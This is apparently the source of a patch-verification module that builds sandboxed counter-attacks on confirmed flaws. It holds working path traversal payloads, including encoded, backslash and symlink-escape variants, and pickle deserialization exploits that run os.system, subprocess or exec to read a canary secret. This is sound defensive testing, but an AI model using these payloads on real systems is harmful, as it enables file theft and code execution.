"""Red — the counter-attack agent (Day 4: deterministic variant library).

Red receives a patched tree and tries to make the *confirmed* claim
fire again. It re-uses the Prover's harness conventions verbatim (the
same preludes, the same ``SENTRYMESH_RESULT_<nonce>`` protocol, the
same SandboxManager), so a Red canary hit is the same kind of fact as
a Prover confirmation — observed by the sandbox, never asserted by
the agent.

Variant library (per class):

path traversal (Python + JS)
    ``red-standard-wrapper``   the original payload set, but driven
                               through the target's public wrapper
                               entry (dispatch/route) instead of the
                               sink function — tests that Blue patched
                               the sink, not just the demoed call site.
    ``red-symlink-escape``     a symlink planted *inside* the storage
                               root, pointing at the canary directory;
                               the payload reads through it. Defeats
                               string-prefix and resolve-only patches;
                               only a realpath containment check holds.
    ``red-encoded-traversal``  URL-encoded ``../`` sequences.
    ``red-backslash-traversal`` backslash separators.

pickle deserialization (Python)
    ``red-wrapper-exec``       the original ``__reduce__``/exec payload
                               through the wrapper entry.
    ``red-reduce-os-system``   ``__reduce__`` returning ``os.system``.
    ``red-reduce-subprocess``  ``__reduce__`` returning
                               ``subprocess.check_output`` (canary
                               returns as the call's value).

Every variant is run against the *original* tree once (baseline) and
against each patch revision. A variant only counts as discriminating
evidence when it fires on the original and is stopped by the patch;
a variant that fires on a patch revision *breaks* that revision.
"""
from __future__ import annotations

import ast
import json
import os
import re
import secrets
import shutil
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Optional

from sentrymesh.prover import templates
from sentrymesh.prover.prover import _force_rmtree, parse_result, plan_revisions
from sentrymesh.sandbox.manager import BudgetExhausted, SandboxManager
from sentrymesh.schemas import Claim, RedAttempt

EventSink = Callable[[str, dict], None]

LINK_NAME = "sm_link_out"


@dataclass
class Variant:
    variant_id: str
    technique: str
    mode: str               # traversal: standard|symlink|encoded|backslash; pickle: exec|os-system|subprocess
    entry_kind: str = "sink"        # "sink" | "wrapper"
    arg_style: str = "payload"      # "payload" | "dict-name"


def variants_for(claim: Claim) -> list[Variant]:
    if claim.vuln_class in ("path-traversal", "js-path-traversal"):
        return [
            Variant("red-standard-wrapper",
                    "original payload set driven through the public wrapper entry",
                    "standard", entry_kind="wrapper", arg_style="dict-name"),
            Variant("red-symlink-escape",
                    "symlink planted inside the storage root pointing at the canary dir; "
                    "payload reads through it",
                    "symlink"),
            Variant("red-encoded-traversal",
                    "URL-encoded ../ sequences (%2e%2e%2f, ..%2f, %2e%2e/)",
                    "encoded"),
            Variant("red-backslash-traversal",
                    "backslash separators (..\\..\\...)",
                    "backslash"),
        ]
    if claim.vuln_class == "pickle-deserialization":
        return [
            Variant("red-wrapper-exec",
                    "original __reduce__/exec payload driven through the wrapper entry",
                    "exec", entry_kind="wrapper"),
            Variant("red-reduce-os-system",
                    "__reduce__ returning os.system (shell copies the canary into scratch)",
                    "os-system"),
            Variant("red-reduce-subprocess",
                    "__reduce__ returning subprocess.check_output(['cat', canary]) "
                    "(canary returns as the call's value)",
                    "subprocess"),
        ]
    return []


# ------------------------------------------------------------- entry planning
def sink_entry(claim: Claim, source: str) -> Optional[str]:
    plans = plan_revisions(claim, source, 1)
    return plans[0].func if plans else None


def wrapper_entry(claim: Claim, source: str, sink: str) -> Optional[str]:
    """A top-level function (not the sink) whose body calls the sink."""
    if claim.vuln_class == "js-path-traversal":
        decls = []
        lines = source.splitlines()
        for i, text in enumerate(lines):
            m = re.match(r"^\s*(?:export\s+)?(?:async\s+)?function\s+([A-Za-z_$][\w$]*)\s*\("
                         r"|^\s*(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:async\s*)?"
                         r"(?:function\b|\([^)]*\)\s*=>)", text)
            if m:
                decls.append((i, m.group(1) or m.group(2)))
        for k, (i, name) in enumerate(decls):
            if name == sink:
                continue
            end = decls[k + 1][0] if k + 1 < len(decls) else len(lines)
            body = "\n".join(lines[i:end])
            if re.search(r"\b" + re.escape(sink) + r"\s*\(", body):
                return name
        return None
    tree = ast.parse(source)
    for node in tree.body:
        if not isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) or node.name == sink:
            continue
        calls = {c.func.id for c in ast.walk(node)
                 if isinstance(c, ast.Call) and isinstance(c.func, ast.Name)}
        if sink in calls:
            return node.name
    return None


# ------------------------------------------------------------------ PoC bodies
_PY_TRAVERSAL_VARIANT = r'''
MODE = __MODE__
ARG_STYLE = __ARG_STYLE__
canary_rel = os.path.relpath(CANARY_PATH, os.sep)
if MODE == "symlink":
    payloads = ["sm_link_out/secret.txt"]
elif MODE == "encoded":
    payloads = ["%2e%2e%2f" * 24 + canary_rel, "..%2f" * 24 + canary_rel,
                "%2e%2e/" * 24 + canary_rel]
elif MODE == "backslash":
    payloads = ["..\\" * 24 + canary_rel.replace("/", "\\")]
else:
    payloads = ["../" * 24 + canary_rel, CANARY_PATH, "....//" * 24 + canary_rel]
canary_readable = os.access(CANARY_PATH, os.R_OK)
trials = []
for p in payloads:
    arg = {"name": p} if ARG_STYLE == "dict-name" else p
    print("[red] calling %s(%r)" % (FUNC, arg))
    r = call(arg)
    r["payload"] = p
    trials.append(r)
emit({"harness_ok": True, "vuln_class": "path-traversal", "function": FUNC,
      "canary_path": CANARY_PATH, "canary_readable": canary_readable, "trials": trials})
'''

_JS_TRAVERSAL_VARIANT = r'''
'use strict';
const path = require('path');
const fs = require('fs');
const NONCE = process.env.SM_RESULT_NONCE || '';
delete process.env.SM_RESULT_NONCE;
const TARGET = process.env.SM_TARGET;
const CANARY_DIR = process.env.SM_CANARY;
const MODULE_REL = __MODULE_REL__;
const FUNC = __FUNC__;
const MODE = __MODE__;
const ARG_STYLE = __ARG_STYLE__;
const CANARY_PATH = path.join(CANARY_DIR, 'secret.txt');
const MOD_PATH = fs.realpathSync(path.join(TARGET, MODULE_REL));
function emit(d) { process.stdout.write('SENTRYMESH_RESULT_' + NONCE + ' ' + JSON.stringify(d) + '\n'); }
const trace = { on: false, opened: [] };
for (const name of ['readFileSync', 'openSync', 'readFile', 'createReadStream', 'open']) {
  const orig = fs[name];
  if (typeof orig !== 'function') continue;
  fs[name] = function (p, ...rest) {
    if (trace.on) trace.opened.push(String(p));
    return orig.call(this, p, ...rest);
  };
}
const mod = require(MOD_PATH);
const fn = mod[FUNC];
if (typeof fn !== 'function') throw new Error('harness: export ' + FUNC + ' is not a function');
function call(arg) {
  trace.on = true; trace.opened = [];
  const rec = {};
  try {
    const out = fn(arg);
    rec.outcome = 'returned';
    rec.returned_type = typeof out;
    rec.returned_len = out && out.length !== undefined ? out.length : null;
    console.log('[red] target returned: ' + String(out).slice(0, 400));
  } catch (e) {
    rec.outcome = 'raised';
    rec.exc_type = (e && e.name) || typeof e;
    rec.exc_msg = String((e && e.message) || e).slice(0, 300);
    rec.raised_in_target = String((e && e.stack) || '').includes(MOD_PATH);
    console.log('[red] target raised ' + rec.exc_type + ': ' + rec.exc_msg);
  } finally { trace.on = false; }
  rec.opened = trace.opened.slice();
  return rec;
}
const canaryRel = path.relative(path.parse(CANARY_PATH).root, CANARY_PATH);
let payloads;
if (MODE === 'symlink') payloads = ['sm_link_out/secret.txt'];
else if (MODE === 'encoded') payloads = ['%2e%2e%2f'.repeat(24) + canaryRel,
  '..%2f'.repeat(24) + canaryRel, '%2e%2e/'.repeat(24) + canaryRel];
else if (MODE === 'backslash') payloads = ['..\\'.repeat(24) + canaryRel.replace(/\//g, '\\')];
else payloads = ['../'.repeat(24) + canaryRel, CANARY_PATH, '....//'.repeat(24) + canaryRel];
let canaryReadable = true;
try { fs.accessSync(CANARY_PATH, fs.constants.R_OK); } catch (e) { canaryReadable = false; }
const trials = [];
for (const p of payloads) {
  const arg = ARG_STYLE === 'dict-name' ? { name: p } : p;
  console.log('[red] calling ' + FUNC + '(' + JSON.stringify(arg) + ')');
  const r = call(arg); r.payload = p; trials.push(r);
}
emit({ harness_ok: true, vuln_class: 'js-path-traversal', function: FUNC,
       canary_path: CANARY_PATH, canary_readable: canaryReadable, trials });
'''

_PY_PICKLE_VARIANT = r'''
import pickle
MODE = __MODE__
MARKER = os.path.join(SCRATCH, "pwned.txt")

if MODE == "os-system":
    class Exploit:
        def __reduce__(self):
            return (os.system, ("cat " + CANARY_PATH + " > " + MARKER,))
elif MODE == "subprocess":
    import subprocess
    class Exploit:
        def __reduce__(self):
            return (subprocess.check_output, (["cat", CANARY_PATH],))
else:
    class Exploit:
        def __reduce__(self):
            code = ("import os;open(os.path.join(os.environ['SM_SCRATCH'],'pwned.txt'),'w')"
                    ".write(open(os.path.join(os.environ['SM_CANARY'],'secret.txt')).read())")
            return (exec, (code,))

if os.path.exists(MARKER):
    raise RuntimeError("harness: marker exists before the attack")
canary_readable = os.access(CANARY_PATH, os.R_OK)
print("[red] control: benign pickle through %s" % FUNC)
control = call(pickle.dumps({"sm_control": 1}))
print("[red] attack: %s payload through %s" % (MODE, FUNC))
attack = call(pickle.dumps(Exploit()))
emit({"harness_ok": True, "vuln_class": "pickle-deserialization", "function": FUNC,
      "canary_readable": canary_readable, "control": control, "attack": attack,
      "marker_written": os.path.exists(MARKER)})
'''


def render_variant_poc(claim: Claim, variant: Variant, entry: str) -> tuple[str, str]:
    """Return (language, poc_source) for one Red variant."""
    if claim.vuln_class == "path-traversal":
        src = templates._fill(templates._PY_PRELUDE + _PY_TRAVERSAL_VARIANT,
                              MODULE_REL=claim.file, FUNC=entry,
                              MODE=variant.mode, ARG_STYLE=variant.arg_style)
        return "python", src
    if claim.vuln_class == "js-path-traversal":
        src = templates._fill(_JS_TRAVERSAL_VARIANT,
                              MODULE_REL=claim.file, FUNC=entry,
                              MODE=variant.mode, ARG_STYLE=variant.arg_style)
        return "node", src
    if claim.vuln_class == "pickle-deserialization":
        src = templates._fill(templates._PY_PRELUDE + _PY_PICKLE_VARIANT,
                              MODULE_REL=claim.file, FUNC=entry, MODE=variant.mode)
        return "python", src
    raise ValueError(f"no Red variants for vuln class {claim.vuln_class!r}")


# -------------------------------------------------------------------- runner
class RedRunner:
    """Stages a target copy per variant, plants the canary (and, for the
    symlink variant, a symlink inside every ``storage`` directory), and
    executes the variant PoC through the shared SandboxManager."""

    def __init__(self, sandbox: SandboxManager, work_root: Path,
                 on_event: Optional[EventSink] = None):
        self.sandbox = sandbox
        self.work_root = Path(work_root)
        self.on_event = on_event or (lambda kind, data: None)

    def _stage(self, claim: Claim, variant: Variant, target_dir: Path,
               label: str) -> tuple[Path, Path, Path, str] | str:
        base = self.work_root / claim.claim_id / label / variant.variant_id
        if base.exists():
            _force_rmtree(base)
        tgt, scratch, canary = base / "target", base / "scratch", base / "canary"
        shutil.copytree(target_dir, tgt, symlinks=True,
                        ignore=shutil.ignore_patterns("__pycache__", "*.pyc", "node_modules"))
        scratch.mkdir(parents=True)
        canary.mkdir(parents=True)
        token = "SMCANARY-" + secrets.token_hex(12)
        (canary / "secret.txt").write_text(token + "\n")
        if variant.mode == "symlink":
            storages = [p for p in tgt.rglob("*")
                        if p.is_dir() and p.name == "storage" and not p.is_symlink()]
            if not storages:
                return "could not stage: no directory named 'storage' in the target tree"
            for storage in storages:
                link = storage / LINK_NAME
                if not link.exists():
                    os.symlink(os.path.relpath(canary, storage), link)
        return tgt, scratch, canary, token

    def run_variant(self, claim: Claim, variant: Variant, target_dir: Path,
                    label: str) -> RedAttempt:
        target_dir = Path(target_dir).resolve()
        src_path = target_dir / claim.file
        source = src_path.read_text(errors="replace") if src_path.is_file() else ""
        sink = sink_entry(claim, source) if source else None
        if variant.entry_kind == "wrapper":
            entry = wrapper_entry(claim, source, sink) if sink else None
            if entry is None:
                return RedAttempt(
                    variant_id=variant.variant_id, technique=variant.technique,
                    entry=sink or "?", canary_hit=False, ran_clean=False,
                    detail="no wrapper entry point (a function calling the sink) "
                           "exists in the target — variant not applicable")
        else:
            entry = sink
        if entry is None:
            return RedAttempt(
                variant_id=variant.variant_id, technique=variant.technique,
                entry="?", canary_hit=False, ran_clean=False,
                detail="no callable entry point could be planned for the claim")

        staged = self._stage(claim, variant, target_dir, label)
        if isinstance(staged, str):
            return RedAttempt(
                variant_id=variant.variant_id, technique=variant.technique,
                entry=entry, canary_hit=False, ran_clean=False, detail=staged)
        tgt, scratch, canary, token = staged
        language, poc_source = render_variant_poc(claim, variant, entry)
        nonce = secrets.token_hex(8)
        self.on_event("red_start", {"claim_id": claim.claim_id, "variant": variant.variant_id,
                                    "label": label, "entry": entry})
        try:
            res = self.sandbox.run(language=language, poc_source=poc_source, target_dir=tgt,
                                   scratch_dir=scratch, canary_token=token, canary_dir=canary,
                                   extra_env={"SM_RESULT_NONCE": nonce})
        except BudgetExhausted as e:
            return RedAttempt(
                variant_id=variant.variant_id, technique=variant.technique,
                entry=entry, canary_hit=False, ran_clean=False,
                detail=f"sandbox budget exhausted: {e}")
        (scratch.parent / "transcript.txt").write_text(res.transcript)
        parsed = parse_result(res.stdout, nonce)
        ran_clean = parsed is not None and bool(parsed.get("harness_ok"))
        if res.canary_hit:
            detail = (f"canary token observed in {res.canary_location} — the attack "
                      f"through {entry}() reached the canary")
        elif not ran_clean:
            tail = [ln for ln in res.stderr.strip().splitlines() if ln.strip()]
            detail = (f"PoC did not produce a clean result line "
                      f"(exit {res.exit_code}): {(tail[-1] if tail else 'no stderr')[:200]}")
        else:
            n = len(parsed.get("trials") or []) or (1 if parsed.get("attack") else 0)
            detail = (f"attack executed through {entry}() ({n} payload trial(s)); "
                      "canary not reached")
        self.on_event("red_done", {"claim_id": claim.claim_id, "variant": variant.variant_id,
                                   "label": label, "canary_hit": res.canary_hit,
                                   "ran_clean": ran_clean, "backend": res.sandbox_backend})
        return RedAttempt(
            variant_id=variant.variant_id, technique=variant.technique,
            entry=entry, canary_hit=res.canary_hit, ran_clean=ran_clean,
            detail=detail, sandbox_backend=res.sandbox_backend)
